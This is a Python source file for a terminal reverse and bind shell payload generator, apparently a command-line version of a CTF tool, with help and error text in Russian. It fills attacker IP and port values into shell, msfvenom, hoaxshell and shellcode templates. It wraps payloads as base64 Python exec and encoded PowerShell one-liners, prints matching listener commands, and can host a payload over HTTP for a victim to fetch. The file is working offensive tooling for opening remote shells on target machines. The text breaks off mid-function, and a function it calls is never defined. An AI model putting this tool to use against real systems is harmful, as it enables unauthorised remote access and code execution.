#!/usr/bin/env python3
"""Reverse / bind shell, msfvenom, hoaxshell and shellcode generator for CTFs.

Payload database is bundled in payloads.json from https://github.com/0dayCTF/reverse-shell-generator
(MIT License, Copyright (c) 2022 Ryan Montgomery) plus extra variants from the original script.
"""

import argparse
import base64
import ipaddress
import json
import os
import re
import shutil
import subprocess
import sys
import urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

DATA_PATH = Path(__file__).resolve().with_name('payloads.json')

CATEGORIES = {
    'reverse': 'ReverseShell',
    'bind': 'BindShell',
    'msfvenom': 'MSFVenom',
    'hoaxshell': 'HoaxShell',
    'assembled': 'Assembled',
}

CATEGORY_ALIASES = {
    'reverse': 'reverse', 'rev': 'reverse', 'reverseshell': 'reverse', 'reverse-shell': 'reverse',
    'bind': 'bind', 'bindshell': 'bind', 'bind-shell': 'bind',
    'msfvenom': 'msfvenom', 'msf': 'msfvenom', 'venom': 'msfvenom',
    'hoaxshell': 'hoaxshell', 'hoax': 'hoaxshell',
    'assembled': 'assembled', 'shellcode': 'assembled', 'asm': 'assembled',
    'all': 'all',
}

OS_CHOICES = ('all', 'linux', 'windows', 'mac')

ENCODING_ALIASES = {
    'none': 'None',
    'url': 'encodeURL', 'encodeurl': 'encodeURL', 'uri': 'encodeURL',
    'double-url': 'encodeURLDouble', 'doubleurl': 'encodeURLDouble',
    'encodeurldouble': 'encodeURLDouble', 'url2': 'encodeURLDouble',
    'base64': 'Base64', 'b64': 'Base64',
}

INTERPRETER_PATTERNS = {
    'bash': [r'\bbash\b'],
    'sh': [r'^sh\b'],
    'nc': [r'^nc\b', r'^nc\.exe', r'busybox nc', r'netcat'],
    'ncat': [r'^ncat'],
    'python': [r'python'],
    'php': [r'^php'],
    'perl': [r'^perl'],
    'ruby': [r'^ruby'],
    'powershell': [r'powershell', r'powercat'],
    'socat': [r'socat'],
    'awk': [r'^awk'],
    'lua': [r'^lua'],
    'java': [r'^java'],
    'golang': [r'golang'],
    'c': [r'^c$', r'^c windows$'],
    'csharp': [r'^c#'],
    'node': [r'node\.js', r'^javascript'],
    'openssl': [r'openssl'],
    'telnet': [r'^telnet'],
    'curl': [r'^curl'],
    'rustcat': [r'rustcat'],
    'haskell': [r'haskell'],
    'zsh': [r'^zsh'],
    'groovy': [r'groovy'],
    'dart': [r'dart'],
    'crystal': [r'crystal'],
    'vlang': [r'vlang'],
    'sqlite3': [r'sqlite3'],
}

INTERPRETER_ALIASES = {
    'netcat': 'nc', 'nc.exe': 'nc', 'busybox': 'nc',
    'python2': 'python', 'python3': 'python', 'py': 'python',
    'ps': 'powershell', 'pwsh': 'powershell', 'powershell.exe': 'powershell',
    'c#': 'csharp', 'cs': 'csharp', 'dotnet': 'csharp',
    'node.js': 'node', 'nodejs': 'node', 'javascript': 'node', 'js': 'node',
    'go': 'golang', 'shell': 'bash', 'sh': 'sh',
}

HOAX_TYPES = {
    'Windows CMD cURL': 'cmd-curl',
    'PowerShell IEX': 'ps-iex',
    'PowerShell IEX Constr Lang Mode': 'ps-iex-cm',
    'PowerShell Outfile': 'ps-outfile',
    'PowerShell Outfile Constr Lang Mode': 'ps-outfile-cm',
    'Windows CMD cURL https': 'cmd-curl -c /your/cert.pem -k /your/key.pem',
    'PowerShell IEX https': 'ps-iex -c /your/cert.pem -k /your/key.pem',
    'PowerShell IEX Constr Lang Mode https': 'ps-iex-cm -c /your/cert.pem -k /your/key.pem',
    'PowerShell Constr Lang Mode IEX https': 'ps-iex-cm -c /your/cert.pem -k /your/key.pem',
    'PowerShell Outfile https': 'ps-outfile -c /your/cert.pem -k /your/key.pem',
    'PowerShell Outfile Constr Lang Mode https': 'ps-outfile-cm -c /your/cert.pem -k /your/key.pem',
}

UDP_NAMES = {'Bash udp', 'ncat udp'}
CONTROL_TAGS = {'py-code', 'py-base64'}


class Palette:
    def __init__(self, enabled):
        self.enabled = enabled

    def _wrap(self, code, text):
        return f'\033[{code}m{text}\033[0m' if self.enabled else text

    def blue(self, text):
        return self._wrap('1;34', text)

    def red(self, text):
        return self._wrap('1;31', text)

    def green(self, text):
        return self._wrap('1;32', text)

    def yellow(self, text):
        return self._wrap('1;33', text)

    def cyan(self, text):
        return self._wrap('1;36', text)

    def dim(self, text):
        return self._wrap('2', text)


def load_data():
    try:
        return json.loads(DATA_PATH.read_text(encoding='utf-8'))
    except FileNotFoundError:
        sys.exit(f'Файл базы нагрузок не найден: {DATA_PATH}')
    except json.JSONDecodeError as exc:
        sys.exit(f'Ошибка разбора {DATA_PATH}: {exc}')


def normalize_category(value):
    key = value.strip().lower()
    if key not in CATEGORY_ALIASES:
        raise argparse.ArgumentTypeError(
            f'неизвестная категория {value!r} (доступно: reverse, bind, msfvenom, hoaxshell, assembled, all)'
        )
    return CATEGORY_ALIASES[key]


def normalize_os(value):
    key = value.strip().lower()
    if key not in OS_CHOICES:
        raise argparse.ArgumentTypeError(f'неизвестная ОС {value!r} (доступно: {", ".join(OS_CHOICES)})')
    return key


def normalize_encoding(value):
    key = value.strip().lower()
    if key not in ENCODING_ALIASES:
        raise argparse.ArgumentTypeError('неизвестное кодирование (доступно: none, url, double-url, base64)')
    return ENCODING_ALIASES[key]


def normalize_port(value):
    try:
        port = int(value)
    except ValueError as exc:
        raise argparse.ArgumentTypeError(f'порт должен быть числом: {value!r}') from exc
    if not 1 <= port <= 65535:
        raise argparse.ArgumentTypeError(f'порт вне диапазона 1-65535: {port}')
    return port


def normalize_python_bin(version):
    if not version:
        return 'python'
    version = str(version).strip()
    if version.startswith('python'):
        version = version[len('python'):]
    if not re.fullmatch(r'[0-9.]*', version):
        raise ValueError(f'некорректная версия Python: {version!r}')
    return f'python{version}'


def canonical_interpreter(name):
    key = name.strip().lower()
    return INTERPRETER_ALIASES.get(key, key)


def item_category_key(item):
    meta = item['meta']
    for short, full in CATEGORIES.items():
        if full in meta:
            return short
    return 'reverse'


def item_os(item):
    return [os_name for os_name in ('linux', 'windows', 'mac') if os_name in item['meta']]


def item_interpreters(item):
    name = item['name'].lower()
    found = set()
    for interp, patterns in INTERPRETER_PATTERNS.items():
        if any(re.search(p, name) for p in patterns):
            found.add(interp)
    for tag in item.get('tags', []):
        if tag not in CONTROL_TAGS:
            found.add(tag)
    return found


def filter_items(data, category='reverse', os_filter='all', interpreter=None, search=None, names=None):
    commands = data['commands']
    if category != 'all':
        commands = [c for c in commands if item_category_key(c) == category]
    if os_filter != 'all':
        commands = [c for c in commands if os_filter in item_os(c)]
    if interpreter:
        interp = canonical_interpreter(interpreter)
        if interp in INTERPRETER_PATTERNS:
            commands = [c for c in commands if interp in item_interpreters(c)]
        else:
            needle = interpreter.lower()
            commands = [c for c in commands if needle in c['name'].lower()]
    if search:
        needle = search.lower()
        commands = [c for c in commands if needle in c['name'].lower()]

    if not names:
        return commands

    chosen = []
    seen = set()
    for raw in names:
        query = raw.strip()
        exact = [c for c in commands if c['name'].lower() == query.lower()]
        if not exact and query.isdigit():
            idx = int(query) - 1
            exact = [commands[idx]] if 0 <= idx < len(commands) else []
        if not exact:
            exact = [c for c in commands if query.lower() in c['name'].lower()]
        for item in exact:
            if id(item) not in seen:
                seen.add(id(item))
                chosen.append(item)
    return chosen


def url_encode(text, double=False):
    encoded = urllib.parse.quote(text, safe='')
    if double:
        encoded = urllib.parse.quote(encoded, safe='')
    return encoded


def to_bytes(ip, port):
    try:
        ip_bytes = ipaddress.IPv4Address(ip).packed
        ip_hex = ''.join(f'\\x{b:02x}' for b in ip_bytes)
    except ValueError:
        parts = ip.split('.')
        if len(parts) == 4:
            octets = []
            for part in parts:
                try:
                    num = int(part)
                    octets.append(f'\\x{num:02x}' if 0 <= num <= 255 else '\\x..')
                except ValueError:
                    octets.append('\\x..')
            ip_hex = ''.join(octets)
        else:
            ip_hex = '\\x..\\x..\\x..\\x..'
    port_hex = f'{int(port):04x}'
    port_bytes = f'\\x{port_hex[:2]}\\x{port_hex[2:]}'
    return ip_hex, port_bytes


def apply_encoding(command, encoding):
    if encoding == 'Base64':
        return base64.b64encode(command.encode('utf-8')).decode('ascii')
    if encoding == 'encodeURL':
        return url_encode(command)
    if encoding == 'encodeURLDouble':
        return url_encode(command, double=True)
    return command


def render_payload(data, item, ip, port, shell='sh', encoding='None', python_bin='python'):
    category = item_category_key(item)
    tags = item.get('tags', [])

    if item['name'] == 'PowerShell #3 (Base64)':
        inner = data['specialCommands']['PowerShell payload']
        inner = inner.replace('{ip}', ip).replace('{port}', str(port)).replace('{shell}', shell)
        command = 'powershell -e ' + base64.b64encode(inner.encode('utf-16-le')).decode('ascii')
    elif item['name'] == 'PowerShell #5 (stderr support) (Base64)':
        inner = data['specialCommands']['PowerShell +stderr payload']
        inner = inner.replace('{ip}', ip).replace('{port}', str(port)).replace('{shell}', shell)
        command = 'powershell -e ' + base64.b64encode(inner.encode('utf-16-le')).decode('ascii')
    elif 'py-code' in tags or 'py-base64' in tags:
        code = item['command'].replace('{ip}', ip).replace('{port}', str(port)).replace('{shell}', shell)
        if 'py-base64' in tags:
            b64 = base64.b64encode(code.encode('utf-8')).decode('ascii')
            command = f'{python_bin} -c "import base64;exec(base64.b64decode(b\'{b64}\').decode(\'utf-8\'))"'
        else:
            command = f"{python_bin} -c '{code}'"
    else:
        template = item['command']
        if category == 'assembled':
            sub_ip, sub_port = to_bytes(ip, port)
        else:
            sub_ip, sub_port = ip, str(port)
        command = (template.replace('{ip}', sub_ip)
                   .replace('{port}', sub_port)
                   .replace('{shell}', shell)
                   .replace('{python}', python_bin))

    return apply_encoding(command, encoding)


def msfvenom_payload_from(command, default='windows/x64/meterpreter/reverse_tcp'):
    match = re.search(r'\s+-p\s+([a-zA-Z0-9/_.-]+)', command)
    return match.group(1) if match else default


def adapt_listener_udp(template):
    command = template
    if re.match(r'^nc\s', command) and not re.search(r'\s-u(\s|$)', command):
        return re.sub(r'^(nc)(\s+)', r'\1 -u\2', command), None
    if command.startswith('nc -lvn ') and not re.search(r'\s-u(\s|$)', command):
        return command.replace('nc -lvn ', 'nc -lun ', 1), None
    if re.match(r'^ncat(\s|\.|\s--ssl)', command):
        if '--ssl' in command:
            return command, 'ncat с --ssl (TLS) не поддерживает UDP; используйте другой слушатель.'
        if not re.search(r'\s-u(\s|$)', command):
            return re.sub(r'^(ncat(\.exe)?)(\s+)', r'\1 -u\3', command), None
        return command, None
    if re.match(r'^busybox nc\s', command) and not re.search(r'\s-u(\s|$)', command):
        return re.sub(r'^(busybox nc)(\s+)', r'\1 -u\2', command), None
    if command.startswith('rlwrap -cAr nc ') and not re.search(r'\s-u(\s|$)', command):
        return re.sub(r'^(rlwrap -cAr nc)(\s+)', r'\1 -u\2', command), None
    if command.startswith('rcat listen') and not re.search(r'\s-u(\s|$)', command):
        return re.sub(r'^(rcat listen)(\s+)', r'\1 -u\2', command), None
    if re.match(r'^python3 -m pwncat( -m windows)?\s', command) and not re.search(r'\s-u(\s|$)', command):
        return re.sub(r'^(python3 -m pwncat( -m windows)?)(\s+)', r'\1 -u\3', command), None
    if command.startswith('socat'):
        return command.replace('TCP-LISTEN:', 'UDP-LISTEN:').replace('TCP:', 'UDP:'), None
    if command.startswith('openssl'):
        return 'openssl s_server -dtls -accept {port} -cert server-cert.pem -key server-key.pem', (
            'Для UDP используется DTLS-листенер; сгенерируйте server-cert.pem и server-key.pem заранее.'
        )
    for prefix, reason in [
        ('msfconsole', 'msfconsole в этом генераторе не поддерживает UDP-слушатель для выбранной нагрузки.'),
        ('powercat', 'powercat не поддерживает UDP-слушатели.'),
        ('hoaxshell-listener.py', 'hoaxshell не поддерживает UDP-слушатели.'),
    ]:
        if command.startswith(prefix) or prefix in command:
            return command, reason
    if command.startswith('stty raw -echo;'):
        return command, 'Слушатель windows ConPty не поддерживает UDP.'
    return command, 'Выбранный слушатель может не поддерживать UDP — проверьте вручную.'


def default_listener_for_category(category):
    if category == 'hoaxshell':
        return 'hoaxshell'
    if category == 'msfvenom':
        return 'msfconsole'
    return 'nc'


def resolve_listener_entries(data, selector):
    listeners = data['listenerCommands']
    if selector is None:
        selector = 'nc'
    selector = selector.strip()
    if selector.lower() == 'all':
        return list(listeners)
    if selector.isdigit():
        idx = int(selector) - 1
        if 0 <= idx < len(listeners):
            return [listeners[idx]]
        raise ValueError(f'индекс слушателя {selector} вне диапазона 1-{len(listeners)}')
    exact = [entry for entry in listeners if entry[0].lower() == selector.lower()]
    if exact:
        return exact
    partial = [entry for entry in listeners if selector.lower() in entry[0].lower()]
    if partial:
        return partial
    available = ', '.join(name for name, _ in listeners)
    raise ValueError(f'слушатель {selector!r} не найден. Доступны: {available} (или номер, или all)')


def render_listener(entry, ip, port, item=None, payload_override=None, udp=False, use_sudo=True):
    name, template = entry
    warning = None
    if udp or (item is not None and item['name'] in UDP_NAMES):
        template, warning = adapt_listener_udp(template)
        udp = True

    payload_type = 'windows/x64/meterpreter/reverse_tcp'
    if payload_override:
        payload_type = payload_override
    elif item is not None:
        payload_type = msfvenom_payload_from(item['command'], payload_type)

    hoax_type = 'cmd-curl'
    if item is not None:
        hoax_type = HOAX_TYPES.get(item['name'], 'cmd-curl')

    command = (template.replace('{port}', str(port))
               .replace('{ip}', ip)
               .replace('{payload}', payload_type)
               .replace('{type}', hoax_type))
    if use_sudo and port < 1024 and not command.startswith('sudo '):
        command = 'sudo ' + command
    return name, command, warning


def render_legacy(data, ltype, ip, port, version=None):
    key = ltype.strip().lower()
    if key not in data['legacy']:
        raise ValueError(key)
    spec = data['legacy'][key]
    python_bin = normalize_python_bin(version)
    blocks = []

    if key == 'python':
        shell = 'bash'
        for code in spec['codes']:
            rendered = code.replace('{ip}', ip).replace('{port}', str(port)).replace('{shell}', shell)
            blocks.append((None, f"{python_bin} -c '{rendered}'"))
        for code in spec['codes']:
            rendered = code.replace('{ip}', ip).replace('{port}', str(port)).replace('{shell}', shell)
            b64 = base64.b64encode(rendered.encode('utf-8')).decode('ascii')
            blocks.append((None, f'{python_bin} -c "import base64;exec(base64.b64decode(b\'{b64}\').decode(\'utf-8\'))"'))
        return blocks

    for block in spec['blocks']:
        command = (block['template'].replace('{ip}', ip)
                   .replace('{port}', str(port))
                   .replace('{python}', python_bin))
        blocks.append((block.get('label'), command))
    return blocks


def format_blocks_legacy(blocks, palette):
    lines = []
    for label, command in blocks:
        if label == 'Server':
            lines.append(f"  {palette.blue('Server: ')}{palette.blue(command)}")
        elif label == 'Victim':
            lines.append(f"  {palette.red('Victim: ')}{palette.red(command)}")
        elif label:
            lines.append(f"  {palette.blue(label + ': ')}{palette.blue(command)}")
        else:
            lines.append(palette.blue('  ' + command))
    return '\n\n'.join(lines)


def is_bind_category(item):
    return item_category_key(item) == 'bind'


def format_results(items, rendered, listener_outputs, data, category, palette):
    lines = []
    if listener_outputs:
        lines.append(palette.cyan('Слушатели (Listener):'))
        for lname, lcmd, lwarn in listener_outputs:
            if len(listener_outputs) > 1 or lname:
                lines.append(f"  {palette.green('[' + lname + ']')} {palette.blue(lcmd)}")
            else:
                lines.append('  ' + palette.blue(lcmd))
            if lwarn:
                lines.append(palette.yellow('  Внимание: ' + lwarn))
        lines.append('')

    lines.append(palette.dim(f'Найдено нагрузок: {len(items)}'))
    for item, cmd in zip(items, rendered):
        cat = item_category_key(item)
        os_text = '/'.join(item_os(item)) or 'all'
        interps = ', '.join(sorted(item_interpreters(item))) or '-'
        lines.append(f"{palette.green(item['name'])} {palette.dim(f'({cat}, os: {os_text}, interpreter: {interps})')}")
        lines.append(cmd)
        lines.append('')
    return '\n'.join(lines).rstrip('\n') + '\n'


def format_payload_table(items, palette):
    headers = ('№', 'Название', 'Категория', 'ОС', 'Интерпретаторы')
    rows = []
    for idx, item in enumerate(items, 1):
        rows.append((
            str(idx),
            item['name'],
            item_category_key(item),
            '/'.join(item_os(item)) or 'all',
            ', '.join(sorted(item_interpreters(item))) or '-',
        ))

    widths = [
        max([len(headers[column])] + [len(row[column]) for row in rows])
        for column in range(len(headers))
    ]

    def border(left, middle, right):
        return palette.dim(left + middle.join('─' * (width + 2) for width in widths) + right)

    def format_row(row, header=False):
        cells = []
        for column, (value, width) in enumerate(zip(row, widths)):
            padded = value.rjust(width) if column == 0 else value.ljust(width)
            if header:
                padded = palette.cyan(padded)
            elif column == 1:
                padded = palette.green(padded)
            cells.append(f' {padded} ')
        return '│' + '│'.join(cells) + '│'

    lines = [
        border('┌', '┬', '┐'),
        format_row(headers, header=True),
        border('├', '┼', '┤'),
    ]
    lines.extend(format_row(row) for row in rows)
    lines.append(border('└', '┴', '┘'))
    lines.append(palette.dim(f'Всего: {len(items)}'))
    return '\n'.join(lines) + '\n'


def copy_to_clipboard(text):
    candidates = [
        (['wl-copy'], 'Wayland (wl-copy)'),
        (['xclip', '-selection', 'clipboard'], 'X11 (xclip)'),
        (['xsel', '-b', '-i'], 'X11 (xsel)'),
        (['pbcopy'], 'macOS (pbcopy)'),
    ]
    for cmd, label in candidates:
        if shutil.which(cmd[0]):
            try:
                subprocess.run(cmd, input=text.encode('utf-8'), check=True)
                return True, f'Скопировано в буфер обмена через {label}'
            except subprocess.CalledProcessError:
                continue
    if sys.platform.startswith('win') and shutil.which('clip'):
        try:
            subprocess.run(['clip'], input=text.encode('utf-16-le'), check=True)
            return True, 'Скопировано в буфер обмена через clip'
        except subprocess.CalledProcessError:
            pass
    return False, 'Не найден инструмент буфера обмена (установите xclip, xsel, wl-clipboard или используйте --output)'


def serve_payload(raw_text, host, port):
    body = raw_text.encode('utf-8')

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain; charset=utf-8')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_HEAD(self):
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain; charset=utf-8')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()

        def log_message(self, fmt, *args):
            sys.stderr.write('[http] ' + (fmt % args) + '\n')

    server = HTTPServer((host, port), Handler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()


def build_parser():
    parser = argparse.ArgumentParser(
        prog='revshellgen.py',
        description='Генератор reverse/bind shell, msfvenom, hoaxshell и шеллкодов (аналог revshells.com для терминала).',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f'''Примеры:
  %(prog)s -l 10.10.14.5 -p 4444 -t bash --os linux
  %(prog)s --ip 10.10.14.5 --port 4444 -t python --shell /bin/bash -e base64
  %(prog)s -l 10.10.14.5 -p 4444 -t python --shell /bin/bash -e base64
  %(prog)s -l 10.10.14.5 -p 4444 -n "PowerShell #1" --os windows --listener ncat
  %(prog)s -l 10.10.14.5 -p 4444 --category msfvenom --os windows -n meterpreter
  %(prog)s -l 10.10.14.5 -p 4444 --category assembled --os windows -n "Windows - Reverse TCP (x64)"
  %(prog)s --list --category all --interpreter python
  %(prog)s -l 10.10.14.5 -p 4444 -n "Bash -i" --raw -o shell.sh
  %(prog)s -l 10.10.14.5 -p 4444 -n "Bash -i" --serve 8000
  %(prog)s --interactive

Обратная совместимость со старым скриптом:
  %(prog)s <LHOST> <LPORT> <TYPE> [PYTHON_VERSION]
  Старые TYPE: netcat, bash, file, python, awk, lua, php, perl, ruby, socat, openssl, powershell

База нагрузок: 0dayCTF/reverse-shell-generator ({DATA_PATH.name}) — 135 оригинальных + 27 из исходного скрипта.
''',
    )
    parser.add_argument('lhost', nargs='?', help=argparse.SUPPRESS)
    parser.add_argument('lport', nargs='?', help=argparse.SUPPRESS)
    parser.add_argument('legacy_type', nargs='?', help=argparse.SUPPRESS)
    parser.add_argument('legacy_version', nargs='?', help=argparse.SUPPRESS)

    parser.add_argument('-l', '--lhost', '--ip', '--host', dest='lhost_opt', metavar='LHOST', help='адрес атакующей машины (LHOST)')
    parser.add_argument('-p', '--lport', '--port', dest='lport_opt', type=normalize_port, metavar='LPORT', help='порт прослушивания (LPORT)')
    parser.add_argument('-t', '--type', help='тип/интерпретатор (bash, python, netcat, php...) или категория (reverse, bind, msfvenom, hoaxshell, assembled, all)')
    parser.add_argument('-c', '--category', type=normalize_category, help='категория нагрузок: reverse (по умолчанию), bind, msfvenom, hoaxshell, assembled, all')
    parser.add_argument('--os', type=normalize_os, default=None, help='фильтр ОС: all, linux, windows, mac')
    parser.add_argument('-i', '--interpreter', help='фильтр по интерпретатору (bash, python, perl, php, ruby, nc, ncat, powershell, java, golang...)')
    parser.add_argument('--shell', default='sh', help='оболочка для подстановки {shell} (sh, bash, /bin/bash, zsh, cmd, powershell и т.д.; список: --list-shells)')
    parser.add_argument('-n', '--name', action='append', help='точное имя, подстрока имени или номер из --list (можно указывать несколько раз)')
    parser.add_argument('--search', help='поиск подстроки в названии нагрузки (как поле Name на revshells.com)')
    parser.add_argument('-e', '--encoding', type=normalize_encoding, default=None, help='кодирование: none, url, double-url, base64')
    parser.add_argument('--python-version', help='версия бинарника python для Python-нагрузок (например 3 или 2.7 -> python3 / python2.7)')
    parser.add_argument('--listener', help='слушатель по имени/номеру (по умолчанию nc; для msfvenom — msfconsole, для hoaxshell — hoaxshell), или all — показать все')
    parser.add_argument('--no-listener', action='store_true', help='не выводить команды слушателя')
    parser.add_argument('--list', action='store_true', help='показать список нагрузок, соответствующих фильтрам, и выйти')
    parser.add_argument('--first', action='store_true', help='вывести только первую подходящую нагрузку')
    parser.add_argument('--list-shells', action='store_true', help='показать список доступных оболочек {shell} и выйти')
    parser.add_argument('--list-listeners', action='store_true', help='показать список доступных слушателей и выйти')
    parser.add_argument('--raw', action='store_true', help='вывести только сырую нагрузку без заголовков, цветов и слушателя')
    parser.add_argument('--json', action='store_true', help='вывести результат в формате JSON')
    parser.add_argument('-o', '--output', help='сохранить результат в файл')
    parser.add_argument('--copy', action='store_true', help='скопировать результат в буфер обмена')
    parser.add_argument('--serve', nargs='?', const=8000, type=normalize_port, metavar='HTTP_PORT', help='раздать нагрузку по HTTP (по умолчанию порт 8000) для curl')
    parser.add_argument('--serve-host', default='0.0.0.0', help='адрес привязки для --serve (по умолчанию 0.0.0.0)')
    parser.add_argument('-I', '--interactive', action='store_true', help='интерактивный режим (также запускается при вызове без аргументов в терминале)')
    parser.add_argument('--no-color', action='store_true', help='отключить ANSI-цвета')
    return parser


def interactive_session(data, default_lhost='10.10.10.10', default_lport=9001):
    palette = Palette(sys.stdout.isatty() and not os.environ.get('NO_COLOR'))

    def ask(prompt, default=''):
        suffix = f' [{default}]' if default != '' else ''
        try:
            value = input(f'{prompt}{suffix}: ').strip()
        except EOFError:
            print()
            return default
        return value if value else default

    lhost = ask('LHOST (IP атакующего)', default_lhost)
    try:
        lport = normalize_port(ask('LPORT', str(default_lport)))
    except argparse.ArgumentTypeError as exc:
        print(exc)
        return

    while True:
        print('\nОС: all, linux, windows, mac')
        os_filter = normalize_os_safe(ask('Выбор ОС', 'all'))
        print('Категории: reverse (reverse shell), bind (bind shell), msfvenom, hoaxshell, assembled (шеллкоды), all')
        category = normalize_category_safe(ask('Категория', 'reverse'))
        interpreter = ask('Интерпретатор (bash, python, perl, php...; пусто — все)', '')
        shell = ask('Shell для {shell}', 'sh' if category not in ('hoaxshell',) else 'cmd')
        encoding = normalize_encoding_safe(ask('Кодирование (none, url, double-url, base64)', 'none'))
        listener_sel = ask('Слушатель (имя или номер, all — все)', default_listener_for_category(category))
        python_bin = 'python'

        while True:
            try:
                items = filter_items(data, category=category, os_filter=os_filter, interpreter=interpreter or None)
            except Exception as exc:
                print(exc)
                break

            print(f'\nНайдено: {len(items)}')
            shown = items[:80]
            for idx, item in enumerate(shown, 1):
                os_text = '/'.join(item_os(item)) or 'all'
                print(f'  {idx:3d}) {item["name"]} [{os_text}]')
            if len(items) > len(shown):
                print(f'  ... и ещё {len(items) - len(shown)} (уточните поиск: /текст)')

            try:
                choice = input('\nНомер нагрузки, /поиск по имени, s — настройки, q — выход: ').strip()
            except EOFError:
                return
            if choice.lower() in ('q', 'quit', 'exit'):
                return
            if choice.lower() == 's':
                break

            selected = None
            if choice.startswith('/'):
                query = choice[1:].strip().lower()
                selected = [c for c in items if query in c['name'].lower()]
            elif choice.lower() == 'a':
                selected = items
            elif choice.isdigit():
                idx = int(choice)
                if 1 <= idx <= len(items):
                    selected = [items[idx - 1]]
            else:
                query = choice.lower()
                selected = [c for c in items if query in c['name'].lower()]

            if not selected:
                print('Ничего не выбрано — попробуйте ещё раз.')
                continue

            port = lport
            while True:
                try:
                    rendered = [render_payload(data, it, lhost, port, shell=shell, encoding=encoding, python_bin=python_bin) for it in selected]
                except Exception as exc:
                    print(f'Ошибка генерации: {exc}')
                    break
                listener_outputs = []
                try:
                    for entry in resolve_listener_entries(data, listener_sel):
                        listener_outputs.append(render_listener(entry, lhost, port, item=selected[0]))
                except ValueError as exc:
                    print(exc)
                print()
                print(format_results(selected, rendered, listener_outputs, data, category, palette))
                try:
                    again = input('Enter — к списку, + — увеличить порт на 1, q — выход: ').strip().lower()
                except EOFError:
                    return
                if again in ('q', 'quit', 'exit'):
                    return
                if again in ('+', 'p', '++'):
                    if port >= 65535:
                        print('Порт достиг 65535.')
                    else:
                        port += 1
                        print(f'Порт увеличен: {port}')
                    continue
                break


def normalize_os_safe(value):
    try:
        return normalize_os(value)
    except argparse.ArgumentTypeError:
        return 'all'


def normalize_category_safe(value):
    try:
        return normalize_category(value)
    except argparse.ArgumentTypeError:
        return 'reverse'


def normalize_encoding_safe(value):
    try:
        return normalize_encoding(value)
    except argparse.ArgumentTypeError:
        return 'None'


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    parser = build_parser()
    args = parser.parse_args(argv)

    use_color = (not args.no_color and not os.environ.get('NO_COLOR') and sys.stdout.isatty())
    palette = Palette(use_color)
    data = load_data()

    if args.list_shells:
        print('\n'.join(data['shells']))
        return 0
    if args.list_listeners:
        for idx, (name, template) in enumerate(data['listenerCommands'], 1):
            port_str = str(args.lport_opt or args.lport or 4444)
            print(f'{idx:2d}) {name}: {template.replace("{port}", port_str)}')
        return 0

    if args.interactive or (not argv and sys.stdin.isatty()):
        interactive_session(data, args.lhost_opt or '10.10.10.10', args.lport_opt or 9001)
        return 0

    legacy_keys = set(data['legacy'])
    legacy_invocation = (
        args.legacy_type is not None
        and args.legacy_type.lower() in legacy_keys
        and args.lhost_opt is None and args.lport_opt is None
        and args.type is None and args.name is None and args.search is None
        and args.category is None and args.interpreter is None and not args.list
    )

    if args.list:
        category = args.category or 'all'
        items = filter_items(
            data,
            category=category,
            os_filter=args.os or 'all',
            interpreter=args.interpreter or (args.type if args.type and args.type.lower() not in CATEGORY_ALIASES else None),
            search=args.search,
            names=args.name,
        )
        sys.stdout.write(format_payload_table(items, palette))
        return 0

    pos_lhost, pos_lport = args.lhost, args.lport
    if args.lhost_opt is not None and pos_lport is None and pos_lhost is not None and pos_lhost.isdigit():
        pos_lport, pos_lhost = pos_lhost, None

    ip = args.lhost_opt or pos_lhost
    port_value = args.lport_opt if args.lport_opt is not None else pos_lport
    if ip is None or port_value is None:
        parser.error('укажите адрес и порт через -l/--lhost и -p/--lport')
    try:
        port = normalize_port(port_value)
    except argparse.ArgumentTypeError as exc:
        parser.error(str(exc))

    if args.legacy_type is not None and not legacy_invocation:
        known = ', '.join(sorted(legacy_keys))
        parser.error(
            f'неизвестный позиционный TYPE {args.legacy_type!r} или использован вместе с флагами выбора. '
            f'Старый формат: <LHOST> <LPORT> <TYPE> [PYTHON_VERSION], где TYPE: {known}. '
            'Для нового синтаксиса используйте -t/--type, -n/--name или -c/--category.'
        )

    if legacy_invocation:
        try:
            blocks = render_legacy(data, args.legacy_type, ip, port, args.legacy_version)
        except ValueError as exc:
            parser.error(str(exc))
        text_plain = format_blocks_legacy(blocks, Palette(False))
        text_out = text_plain if args.raw else format_blocks_legacy(blocks, palette)
        return finish_output(args, text_plain, text_out, ip, port)

    category = args.category
    interpreter = args.interpreter
    search = args.search
    names = args.name

    if args.type:
        t_key = args.type.strip().lower()
        if t_key in CATEGORY_ALIASES:
            if category is None:
                category = CATEGORY_ALIASES[t_key]
        else:
            canon = canonical_interpreter(args.type)
            if canon in INTERPRETER_PATTERNS or args.type.lower() in INTERPRETER_ALIASES:
                interpreter = interpreter or args.type
            elif not names and not search:
                search = args.type

    if category is None:
        category = 'all' if names else 'reverse'

    items = filter_items(
        data,
        category=category,
        os_filter=args.os or 'all',
        interpreter=interpreter,
        search=search,
        names=names,
    )

    if args.first and items:
        items = items[:1]

    if not items:
        print('Нагрузки по заданным фильтрам не найдены. Попробуйте --os all, другую -c/--category или --search.', file=sys.stderr)
        return 1

    encoding = args.encoding or 'None'
    try:
        python_bin = normalize_python_bin(args.python_version)
    except ValueError as exc:
        parser.error(str(exc))

    rendered = [
        render_payload(data, item, ip, port, shell=args.shell, encoding=encoding, python_bin=python_bin)
        for item in items
    ]

    listener_outputs = []
    if not (args.no_listener or args.raw or args.json):
        listener_selector = args.listener or default_listener_for_category(category if category != 'all' else item_category_key(items[0]))
        try:
            for entry in resolve_listener_entries(data, listener_selector):
                listener_outputs.append(render_listener(entry, ip, port, item=items[0]))
        except ValueError as exc:
            parser.error(str(exc))

    raw_text = '\n'.join(cmd.rstrip('\n') for cmd in rendered) + '\n'

    if args.json:
        payload = [
            {
                'name': item['name'],
                'category': item_category_key(item),
                'os': item_os(item),
                'interpreters': sorted(item_interpreters(item)),
                'command': cmd,
            }
            for item, cmd in zip(items, rendered)
        ]
        text_plain = json.dumps(payload, ensure_ascii=False, indent=2) + '\n'
        return finish_output(args, text_plain, text_plain, ip, port)

    if args.raw:
        text_plain = raw_text
        text_out = raw_text
    else:
        text_plain = format_results(items, rendered, listener_outputs, data, category, Palette(False))
